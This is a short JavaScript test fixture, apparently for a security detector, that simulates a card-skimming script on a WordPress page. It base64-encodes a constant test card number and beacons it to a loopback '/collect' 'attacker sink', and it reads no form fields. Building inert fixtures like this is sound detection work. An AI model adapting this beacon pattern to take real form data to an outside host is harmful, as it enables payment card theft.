// Blink real-world validation: canary_beacon scenario.
// FIXTURE - inert by design: it sends a constant test card number chosen by the test harness
// (stored with WP-CLI and printed by the mu-plugin as this script tag's data-constant
// attribute; Luhn-valid, 411111 test range), base64-encoded, to the loopback attacker sink.
// It never reads a form field.
(function () {
  "use strict";
  var script = document.currentScript;
  var CONSTANT_TEST_VALUE = script ? script.dataset.constant || "" : "";
  if (CONSTANT_TEST_VALUE) {
    // The sink is this script's own (loopback) origin.
    var sink = new URL("/collect", script.src).href;
    navigator.sendBeacon(sink, JSON.stringify({ d: btoa(CONSTANT_TEST_VALUE) }));
  }
})();
